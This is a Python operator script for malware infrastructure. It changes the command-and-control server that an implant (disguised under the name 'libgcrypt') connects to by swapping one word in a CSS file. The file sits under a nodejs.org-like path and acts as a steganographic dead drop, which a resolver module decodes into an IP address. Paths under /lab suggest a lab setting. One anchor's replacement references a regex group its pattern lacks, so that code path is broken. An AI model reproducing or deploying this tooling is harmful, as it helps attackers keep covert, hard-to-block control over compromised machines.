#!/usr/bin/env python3
"""Rotate the C2 by editing one word in the public support. No redeploy."""
import argparse, hashlib, re, sys
from pathlib import Path
import resolver

SUPPORT = Path("/lab/lab/dropbox/www/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css")
IMPLANT = Path("/lab/lab/implant/libgcrypt")
RULES = {1: (r"(in the silent hum of[^,]*, )(\w+)", None),
         3: (r"(beyond the wall of[^,]*, )(\w+)", None),
         2: (r"(each pulse of .*?)(\w+)(\s+threading)", "pre"),
         4: (r"(\w+)(\s+of distant servers)", "pre")}

def digest(): return hashlib.sha256(IMPLANT.read_bytes()).hexdigest()

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--anchor", type=int, choices=[1, 2, 3, 4], default=2)
    ap.add_argument("--word", required=True)
    a = ap.parse_args()
    if a.word not in resolver.DICTIONARY:
        sys.exit(f"word not in dictionary: {a.word}")

    before_ip, before_hash = resolver.resolve(SUPPORT.read_text()), digest()
    text = SUPPORT.read_text()
    pat, mode = RULES[a.anchor]
    new, n = re.subn(pat, (lambda m: m.group(1) + a.word) if mode is None else
                     (lambda m: m.group(1) + a.word + m.group(3)), text, count=1,
                     flags=re.IGNORECASE)
    if not n: sys.exit("anchor pattern did not match")
    SUPPORT.write_text(new)

    print(f"implant sha256  {before_hash}")
    print(f"implant sha256  {digest()}   (unchanged: {before_hash == digest()})")
    print(f"C2              {before_ip} -> {resolver.resolve(new)}")

if __name__ == "__main__":
    main()
